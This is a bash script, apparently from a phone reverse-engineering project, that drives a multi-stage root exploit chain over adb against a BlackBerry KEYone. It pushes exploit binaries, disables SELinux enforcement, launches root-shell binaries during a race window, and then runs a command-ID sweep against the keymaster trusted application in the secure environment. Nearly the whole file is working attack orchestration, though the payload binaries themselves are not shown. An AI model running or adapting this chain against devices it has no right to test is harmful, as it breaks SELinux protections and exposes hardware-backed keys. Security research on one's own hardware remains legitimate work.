#!/bin/bash
# Root-window TA command-ID sweep: stage1 + backgrounded rootsh, then a
# pre-armed qsee_client --probe (keymaster/blackberry command sweep).
cd /home/dev/deeps/keyone-re || exit 1
UPTIME_MIN=${UPTIME_MIN:-150}
GATE_MAX=${GATE_MAX:-20}
HOG_MB=${HOG_MB:-256}
MODE=${MODE:-probe}
echo "=== race_probe start $(date) settle=$UPTIME_MIN gate=$GATE_MAX hog=$HOG_MB mode=$MODE ==="
timeout 120 adb wait-for-device || { echo NO_DEVICE; exit 2; }
adb push tools/qsee_client /data/local/tmp/qsee3 >/dev/null || echo PUSH_QSEE_FAIL
adb push tools/wait_mem.sh /data/local/tmp/wait_mem.sh >/dev/null || echo PUSH_MEM_FAIL
adb push exploits/root-key1/bin/ghostlock-selinux /data/local/tmp/ghostlock-selinux >/dev/null || echo PUSH_SELINUX_FAIL
adb push exploits/root-key1/bin/ghostlock-rootsh /data/local/tmp/ghostlock-rootsh >/dev/null || echo PUSH_ROOTSH_FAIL
adb push exploits/root-key1/bin/ghostlock-rootsh2 /data/local/tmp/ghostlock-rootsh2 >/dev/null || echo PUSH_ROOTSH2_FAIL
adb shell 'chmod 755 /data/local/tmp/qsee3 /data/local/tmp/ghostlock-selinux /data/local/tmp/ghostlock-rootsh /data/local/tmp/ghostlock-rootsh2; chmod 644 /data/local/tmp/wait_mem.sh'
timeout 120 adb shell 'i=0; while [ $i -lt 110 ]; do [ "$(getprop sys.boot_completed)" = 1 ] && break; sleep 1; i=$((i+1)); done; getprop sys.boot_completed'
adb shell 'rm -f /data/local/tmp/ghost_written /data/local/tmp/client.log /data/local/tmp/client_pid /data/local/tmp/probe_*.txt /data/local/tmp/root_go; sync'
echo "--- settle ---"
timeout 300 adb shell "i=0; while [ \$i -lt 300 ]; do u=\$(cut -d. -f1 /proc/uptime); [ \$u -ge $UPTIME_MIN ] && break; sleep 1; i=\$((i+1)); done; cat /proc/uptime"
echo "--- gate ---"
timeout 400 adb shell "sh /data/local/tmp/wait_mem.sh 45000 $GATE_MAX" 2>&1 | tail -3
echo "--- stage1 ---"
adb shell 'nohup /data/local/tmp/ghostlock-selinux > /data/local/tmp/selinux.log 2>&1 &'
timeout 95 adb shell 'i=0; while [ $i -lt 60 ]; do [ -f /data/local/tmp/ghost_written ] && break; sleep 1; i=$((i+1)); done; getenforce' 2>&1 | tail -2
GE=$(timeout 25 adb shell getenforce 2>/dev/null | tr -d '\r')
echo ">>>> GE=[$GE]"
[ "$GE" = "Permissive" ] || { echo NO_WIN; exit 3; }
echo "--- arm probe client ---"
adb shell "nohup env LD_LIBRARY_PATH=/vendor/lib64:/system/lib64 /data/local/tmp/qsee3 --wait-signal --$MODE --ta-wait 0 --hog-mb $HOG_MB > /data/local/tmp/client.log 2>&1 &"
timeout 20 adb shell 'i=0; while [ $i -lt 50 ]; do [ -s /data/local/tmp/client_pid ] && break; sleep 0.2; i=$((i+1)); done; echo armed'
echo "--- stage2 background rootsh ---"
S2_OK=0
for BIN in ghostlock-rootsh ghostlock-rootsh2; do
  adb shell "cd /data/local/tmp && rm -f root_go; nohup ./$BIN > /data/local/tmp/$BIN.log 2>&1 &" >/dev/null 2>&1
  echo ">> launched $BIN"
  DEVLOST=0
  for i in $(seq 1 75); do
    st=$(timeout 6 adb get-state 2>/dev/null | tr -d '\r')
    [ "$st" = "device" ] || { DEVLOST=1; break; }
    r=$(timeout 6 adb shell '[ -f /data/local/tmp/root_go ] && echo yes || echo no' 2>/dev/null | tr -d '\r')
    [ "$r" = "yes" ] && { S2_OK=1; break; }
    sleep 2
  done
  [ "$S2_OK" = 1 ] && break
  [ "$DEVLOST" = 1 ] && { echo ">> device lost during $BIN"; break; }
done
if [ "$S2_OK" != 1 ]; then echo ">>>> STAGE2_FAILED"; exit 4; fi
echo ">>>> STAGE2_OK"
echo "--- wait probe ---"
DONE=0
for i in $(seq 1 240); do
  n=$(timeout 6 adb shell 'grep -cE "probe sweep written|fuzz log written" /data/local/tmp/client.log 2>/dev/null' 2>/dev/null | tr -d '\r')
  [ -n "$n" ] && [ "$n" -ge 1 ] && { DONE=1; break; }
  st=$(timeout 5 adb get-state 2>/dev/null | tr -d '\r'); [ "$st" = "device" ] || { echo ADB_LOST; break; }
  sleep 2
done
echo ">>>> PROBE_DONE=$DONE"
timeout 60 adb shell 'echo "=== client"; tail -40 /data/local/tmp/client.log 2>/dev/null; echo "=== probe files"; ls -l /data/local/tmp/probe_*.txt /data/local/tmp/fuzz_*.txt 2>/dev/null' 2>&1
timeout 60 adb pull /data/local/tmp/client.log /tmp/probe_client.log >/dev/null 2>&1 || true
adb shell 'ls /data/local/tmp/probe_*.txt /data/local/tmp/fuzz_*.txt 2>/dev/null' | tr -d '\r' | while read f; do [ -n "$f" ] && adb pull "$f" "/tmp/$(basename "$f")" >/dev/null 2>&1; done
ls -l /tmp/probe_*.txt /tmp/fuzz_*.txt 2>/dev/null
echo "=== race_probe end $(date) ==="
